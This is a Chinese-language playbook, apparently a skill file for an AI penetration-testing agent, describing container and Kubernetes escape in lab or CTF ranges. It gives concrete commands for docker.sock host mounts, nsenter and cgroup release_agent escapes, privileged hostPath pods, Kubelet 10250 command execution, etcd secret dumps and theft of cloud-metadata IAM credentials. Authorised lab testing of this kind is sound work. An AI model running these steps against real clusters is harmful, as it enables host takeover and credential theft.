---
name: cloud-k8s-escape
description: 容器与 K8s 云原生逃逸工作流：先用 /.dockerenv、capabilities、docker.sock 判别环境，再 activate_profile("cloud") 切到云工具箱，用 cdk、ServiceAccount Token/RBAC、Kubelet 10250、etcd 2379、云 Metadata 169.254.169.254 做定向枚举与逃逸验证。遇到容器逃逸或云原生靶场时使用。
---

# 云原生容器/K8s 逃逸 Playbook

**全部探测与逃逸只允许在当前 task_scope 登记的靶场/目标内进行；不扫描宿主机外网段或外部云租户。越界目标会被 ScopeGuard 直接拒绝。**

## 第一步：判别容器与权限环境

先低成本收集身份与隔离面，不盲扫网络：

```bash
ls -la /.dockerenv 2>/dev/null; cat /proc/1/cgroup 2>/dev/null
cat /proc/self/status | grep -E 'CapEff|CapBnd'
ls -la /var/run/docker.sock /run/containerd/containerd.sock 2>/dev/null
ls -la /var/run/secrets/kubernetes.io/serviceaccount/ 2>/dev/null
ip addr; ip route
```

归因（记 fact）：
- `/var/run/docker.sock` 可读写 → Docker Socket 逃逸面。
- `CapEff` 含 `CAP_SYS_ADMIN` 或 `--privileged` → 特权容器 / cgroup / nsenter 逃逸面。
- 存在 `serviceaccount/token` → K8s Pod 内，走 RBAC / API 提权路线。
- 无容器特征且能访问云链路本地地址 → 云主机 Metadata / 存储 / Registry 路线。

## 第二步：激活云工具箱

需要 `kubectl`、`cdk`、`etcdctl`、`crictl`、`trivy`、`yq`、`boto3` 时切到 cloud Profile：

```
activate_profile("cloud")
```

镜像未就绪会自动降级主容器，按已有工具做等效请求。

## 第三步：按逃逸面定向枚举

1. **Docker Socket**：`docker -H unix:///var/run/docker.sock version`；无 CLI 时用 `curl --unix-socket /var/run/docker.sock` 调 `/containers/create` 挂载宿主机 `/` 到 `/host` 后 `chroot /host`。
2. **特权容器/cgroup**：`nsenter -t 1 -m -u -i -n -p -- sh`；cgroup v1 写 `release_agent` 触发宿主机命令；用 `cdk evaluate` 列出可用逃逸链。
3. **K8s ServiceAccount**：读 token 与 namespace，`kubectl auth can-i --list` 枚举权限；有 `create pods` 就建挂 hostPath `/` 的特权 Pod，有 `get secrets` 提 Secret。
4. **Kubelet 10250**：`curl -sk https://TARGET:10250/pods` 列 Pod，再 `POST /run/<ns>/<pod>/<container> -d cmd=id` 验证执行。
5. **API Server / Dashboard**：探测 `6443`、`8080`、`8443` 的 `/api/v1/namespaces`、`/version` 匿名访问与 Dashboard skip-login。
6. **etcd 2379**：`etcdctl --endpoints=http://TARGET:2379 endpoint health`，`get / --prefix --keys-only` 查 `/registry/secrets`，或 `/v3/kv/range`。
7. **云 Metadata**：`curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/`；IMDSv2 先 `PUT /latest/api/token` 拿 token 再带 header。
8. **对象存储/Registry**：S3/OSS/COS 匿名 `list-type=2` 与 STS `GetCallerIdentity`；私有 Registry `/v2/_catalog` 与 Harbor `/api/v2.0/projects` 拉 layer 找凭据。

## 第四步：验证与收口

- 每条线索都要有可判定信号：读到宿主机文件、拿到角色凭据、命令回显或 Secret 明文。
- 拿到 flag/证据后停止扩散，记录命中的逃逸面与关键请求。
- **反模式**：在容器内盲扫宿主机或 `/24` 外网段，既触发 ScopeGuard 越权拒绝也会超时拖垮任务。
- 计算密集枚举放 `bg_run`，避免阻塞主流程。
